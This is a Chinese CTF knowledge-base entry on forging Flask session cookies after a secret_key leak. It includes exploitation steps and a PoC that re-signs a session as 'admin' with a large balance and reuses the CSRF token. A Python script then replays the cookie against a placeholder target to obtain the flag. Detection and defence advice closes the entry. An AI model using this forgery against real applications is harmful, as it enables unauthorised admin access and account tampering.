---
id: ctf-web-flask-secret-key-session-cookie-forge-balance
title: Flask secret_key 泄露后伪造 session：flask-session-cookie-manager 签入 username=admin 与超大 balance 过 1000000 门槛
type: scenario
domain: ctf
path: ctf/web
technique: flask-secret-key-session-cookie-forge-balance
tags:
- ctf
- web
- flask
- session
- cookie-forging
- itsdangerous
- secret-key
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1385
  verified_at: '2026-12-19T12:33:29+08:00'
  notes: 已对照原文 views.py 与截图核对伪造 session 字段及 admin 不重置逻辑，并修正余额门槛判 g.u(DB 行) 而非 session 的表述；dedup 仅命中自身；未实机复现
url: /docs/ctf/web/ctf-web-flask-secret-key-session-cookie-forge-balance/
draft: false
kb_aliases:
- Flask session 伪造
- secret_key 签 session
- flask-session-cookie-manager
- 余额门槛 绕过 session
- 伪造 admin session
---

## 一句话结论

Flask 源码泄露 `app.secret_key` 后可用 `flask-session-cookie-manager`（`session_cookie_manager.py encode -s <secret> -t "{...}"`）自签任意 session：把 `username` 设成 `admin`（`before_request` 按 session 的 username 查库得 `g.u`=admin 行，且 `if uname == 'admin': return` 跳过重置）并把 `balance`/`count` 写成 `1000000000.0`/`1000000000`；`/getflag` 的 `u.balance < 1000000` 门槛判的是 `g.u`（DB 行）的 balance 而非 session['balance']，admin 行不重置且余额达标即放行（session 里带上原 `csrf_token` 以通过 CSRF 校验）。

## 原理

- Flask 默认 session 是 itsdangerous 签名的 base64(JSON) 存于 `session` cookie：字段值对客户端可见、可改，但改后签名失效；拿到 `app.secret_key` 就能离线重签任意用户/余额/权限字段。
- 应用 `views.py`：`before_request` 先 `reset_account()`：
  - `uname = username = session.get('username')`；`u = User.query.filter_by(username=uname).first()`；
  - `if u: g.u = u; g.flag = '<flag>'; if uname == 'admin': return`（admin 不重置）；
  - 普通用户若 `now - u.ts >= 600` 则 `u.balance = 10000; u.count = 0 ...; session['balance'] = 10000`。
- `/getflag` 检查 `u = getattr(g, 'u'); if not u or u.balance < 1000000: return '{"s": -1, "msg": "error"}'`：`g.u` 是 `before_request` 按 `session['username']` 从 DB 查出的 User 行，门槛判的是该行的 `balance`，不是 session['balance']。`reset_account()` 只对普通用户按 600s 周期把 `u.balance` 写回 10000；伪造 session 把 `username` 置为 `admin` 后命中 `if uname == 'admin': return` 不再重置（示例中 admin 行余额本身已达标），`/getflag` 门槛放行；同时伪造的 `session['balance']=1000000000.0`、`session['count']=1000000000` 使首页显示「余额 1000000000.0 / 游戏币 1000000000 枚」。
- 同时 session 被 Flask-WTF 包了一层 `csrf_token`：伪造时把原 session 里的 `csrf_token` 值原样填入即可（token 与 session 绑定，不校验与用户）。
- 泄露点：文件读取拿到 `app/__init__.py` 中的 `app.secret_key = '9f516783b42730b7888008dd5c15fe66'`（示例）。

## 触发条件

- 拿到 Flask `app.secret_key`（文件读取/源码泄露/配置泄露/弱 key 爆破）。
- 默认客户端 session（`SESSION_TYPE` 未设为 redis/filesystem 等服务端会话）。
- 业务/鉴权按 session 里的不可信字段（如 username）做判断/查库，或存在「admin 不重置」这类特权分支。

## 利用步骤

1. 先拿任意登录后的 `session` cookie，`flask-unsign --decode --cookie '<session>'` 看结构（float 形态 `1000000000.0`/整型、csrf_token 名）。
2. 用泄露的 `secret_key` 重签：`python3 session_cookie_manager.py encode -s '<secret>' -t "{'count': 1000000000, 'username': 'admin', 'csrf_token': '<原值>', 'balance': 1000000000.0}"`。
3. 替换浏览器 `session` cookie 访问首页 → 页面显示 `admin`、余额 `1000000000.0`、游戏币 1000000000 枚。
4. 用同 cookie POST `/getflag`（`field=username` 等）→ 返回 flag 相关 JSON。

## PoC

```bash
# 1) 解码原 session 看字段
python3 flask-unsign --decode --cookie '.eJx...'

# 2) 用泄露的 secret_key 重签
python3 session_cookie_manager.py encode -s '9f516783b42730b7888008dd5c15fe66' \
  -t "{'count': 1000000000, 'username': 'admin', 'csrf_token': '<原 token>', 'balance': 1000000000.0}"
# => .eJxNzTkKgDAURdG9vDpIohmMm5GfCUT9gkMl7t00grc8z...
```

```python
import requests
s = requests.Session()
s.cookies.set('session', '<伪造的 session cookie>')
print(s.get('http://<target>/').text)          # 您的余额为: 1000000000.0 / 游戏币 1000000000 枚
print(s.post('http://<target>/getflag', data={'field': 'username'}).text)
```

## 变体与关联

- 关联：[[web-python-ssti-flask-file-read-secret-key-session-forge]]（读源码拿 secret_key 后伪造 session 触发 SSTI）、[[web-python-framework-flask-proc-self-mem-secret-key-scan]]（/proc/self/maps + mem 扫 SECRET_KEY）、[[web-generic-auth-flask-none-equals-none-cbc-cookie-forgery]]（无签名 CBC 位翻改字段）、[[web-generic-auth-emlog-authkey-mt-seed-cookie-forgery]]。
- 变体：`flask-unsign --sign --secret <key> --cookie "{...}"`；改 `role`/`is_admin`/`balance`/`count`；session 里带 `_fresh`/`_id` 时按 Flask-Login 的字段伪造；用 `itsdangerous.URLSafeTimedSerializer(secret_key)` 直接签。
- 边界：`SESSION_TYPE=redis/filesystem/cachelib` 时 cookie 只有 session id → 签名有效也不控数据；secret_key 若每次重启随机则需读 `/proc` 内存卡；`SESSION_COOKIE_HTTPONLY` 仅防 JS 读、替换 cookie 不受影响；若门槛读的是 DB 行（本例 `g.u.balance`）且对应行余额不达标，仅改 session['balance'] 不够，需靠 username 切到达标的用户行或改库。

## 检测与防御

- 防御：`SECRET_KEY` 高熵且不落源码/不泄露；会话敏感字段（余额/权限）以服务端数据库为准，不要从 session 取；改密/提权后 `session.clear()`；用 Flask-Login + `session_protection='strong'`；敏感操作短 TTL + 二次校验。
- 检测：session cookie 签名校验失败请求激增；同一 session 中 `balance`/`username` 与 DB 不一致；请求 `session` 长度/结构异常（如篡改后的压缩串）；监控 secret_key 出现在文件读取日志里。
